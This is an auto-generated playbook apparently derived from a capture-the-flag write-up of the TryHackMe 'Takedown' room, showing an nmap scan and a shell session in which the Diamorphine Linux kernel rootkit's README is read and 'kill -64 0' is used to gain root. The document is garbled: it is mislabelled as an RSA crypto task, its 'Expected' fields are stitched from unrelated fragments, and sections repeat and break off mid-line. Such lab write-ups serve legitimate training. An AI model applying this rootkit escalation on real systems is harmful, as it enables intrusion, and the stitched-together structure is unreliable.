# Takedown

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8B35C160F88B44F5`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: Takedown.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Takedown.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** Unknown
**Difficulty:** 

## Description

We have reason to believe a corporate webserver has been compromised by RISOTTO GROUP. Cyber interdiction is authorized for this operation. Find their teamserver and take it down.

## Concept

We have reason to believe a corporate webserver has been compromised by RISOTTO GROUP. Cyber interdiction is authorized for this operation. Find their teamserver and take it down.

## Objective

Download Task Files (AUTHOR'S NOTE: This THM room should be treated as a work of fiction. The author of this room does not condone unauthorized hacking of anything for any reason. Hacking back is a crime.) IMPORTANT: Make sure to add the IP address as takedown.thm.local to your /etc/hosts file. Good morning, operator! The Commanding Officer is very excited about this mission. The mission brief is ready for you. Click "Download Task Files" to download the mission brief. Read it carefully! When you are ready, proceed with the operation. Answer the questions below Ready! Completed

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Task 3 User.txt
- Task 4 Root.txt
- Task 4 Root.txt (command 2)

## Tools

nmap, gobuster, dirb, burpsuite, curl, wget, netcat, python, strings, file, wireshark, ghidra, git, docker

## Phases

### flag_recovery: Task 3  User.txt

Enter the value of user.txt Answer the questions below Enter the value of user.txt <REDACTED_FLAG>*

**Expected:** ┌──(witty㉿kali)-[~]
└─$ tac /etc/hosts
{target_ip} takedown.thm.local

┌──(witty㉿kali)-[~/Downloads]
└─$ nmap -sC -sV takedown.thm.local
Starting Nmap 7.93 ( https://nmap.org ) at 2023-06-30 15:49 EDT
Nmap scan report for takedown.thm.local ({target_ip})
Host is up (0.20s latency).
Not shown: 998 closed tcp ports (conn-refused)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.5 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 1d55623c602eb61c5fb4aefa0aa4a94f (RSA)
|   256 f1b59a77c6aa390cb0b5eb53994b87dc (ECDSA)
|_  256 0dfbe49c01495d46c35d4e9926e44596 (ED25519)
80/tcp open  http    nginx 1.23.1
|_http-server-header: nginx/1.23.1
| http-robots.txt: 1 disallowed entry 
|_/favicon.ico
|_http-title: Infinity
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 34.69 seconds

XML Parsing Error: no root elem

### flag_recovery: Task 4  Root.txt

Enter the value of root.txt Answer the questions below Enter the value of root.txt <REDACTED_FLAG>*

Documented artifact:
webadmin-lowpriv@www-infinity:~$ cd /dev/shm
cd /dev/shm
webadmin-lowpriv@www-infinity:/dev/shm$ ls
ls
LICENSE.txt
Makefile
Module.symvers
README.md
diamorphine.c
diamorphine.h
diamorphine.ko
diamorphine.mod
diamorphine.mod.c
diamorphine.mod.o
diamorphine.o
modules.order
webadmin-lowpriv@www-infinity:/dev/shm$ cat README.md
cat README.md
Diamorphine
===========

Diamorphine is a LKM rootkit for Linux Kernels 2.6.x/3.x/4.x/5.x and ARM64

Features
--

- When loaded, the module starts invisible;

- Hide/unhide any process by sending a signal 31;

- Sending a signal 63(to any pid) makes the module become (in)visible;

- Sending a signal 64(to any pid) makes the given user become root;

- Files or directories starting with the MAGIC_PREFIX become invisible;

- Source: https://github.com/m0nad/Diamorphine

Install
--

Verify if the kernel is 2.6.x/3.x/4.x/5.x

**Expected:** Clone the repository
...
Enter the folder
...
Compile
...
Load the module(as root)
...
Then remove the module(as root)
...
References
--
Wikipedia Rootkit
https://en.wikipedia.org/wiki/Rootkit

Linux Device Drivers
http://lwn.net/Kernel/LDD3/

LKM HACKING
https://web.archive.org/web/20140701183221/https://www.thc.org/papers/LKM_HACKING.html

Memset's blog
http://memset.wordpress.com/

Linux on-the-fly kernel patching without LKM
http://phrack.org/issues/58/7.html

WRITING A SIMPLE ROOTKIT FOR LINUX
https://web.archive.org/web/20160620231623/http://big-daddy.fr/repository/Documentation/Hacking/Security/Malware/Rootkits/writing-rootkit.txt

Linux Cross Reference
http://lxr.free-electrons.com/

zizzu0 LinuxKernelModules
https://github.com/zizzu0/LinuxKernelModules/

Linux Rootkits: New Methods for Kernel 5.7+
https://xcellerator.github.io/posts/linux_rootkits_11/

https://github.com/m0nad/Diamorphine

webadmin-lowpriv@www-infinity:/dev/shm$ kill -64 0
kill -64 0
webadmin-lowpriv@www-infinity:/dev/shm$ id
id
uid=0(root) gid=0(root) groups=0(root),1001(webadmin-lowpriv)
webadmin-lowpriv@www-infinity:/dev/shm$ c

### flag_recovery: Task 4  Root.txt (command 2)

Enter the value of root.txt Answer the questions below Enter the value of root.txt <REDACTED_FLAG>*

Documented artifact:
Uninstall
--

The module starts invisible, to remove you need to make it visible

**Expected:** Clone the repository
...
Enter the folder
...
Compile
...
Load the module(as root)
...
Then remove the module(as root)
...
References
--
Wikipedia Rootkit
https://en.wikipedia.org/wiki/Rootkit

Linux Device Drivers
http://lwn.net/Kernel/LDD3/

LKM HACKING
https://web.archive.org/web/20140701183221/https://www.thc.org/papers/LKM_HACKING.html

Memset's blog
http://memset.wordpress.com/

Linux on-the-fly kernel patching without LKM
http://phrack.org/issues/58/7.html

WRITING A SIMPLE ROOTKIT FOR LINUX
https://web.archive.org/web/20160620231623/http://big-daddy.fr/repository/Documentation/Hacking/Security/Malware/Rootkits/writing-rootkit.txt

Linux Cross Reference
http://lxr.free-electrons.com/

zizzu0 LinuxKernelModules
https://github.com/zizzu0/LinuxKernelModules/

Linux Rootkits: New Methods for Kernel 5.7+
https://xcellerator.github.io/posts/linux_rootkits_11/

https://github.com/m0nad/Diamorphine

webadmin-lowpriv@www-infinity:/dev/shm$ kill -64 0
kill -64 0
webadmin-lowpriv@www-infinity:/dev/shm$ id
id
uid=0(root) gid=0(root) groups=0(root),1001(webadmin-lowpriv)
webadmin-lowpriv@www-infinity:/dev/shm$ c

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `Takedown.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Takedown.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
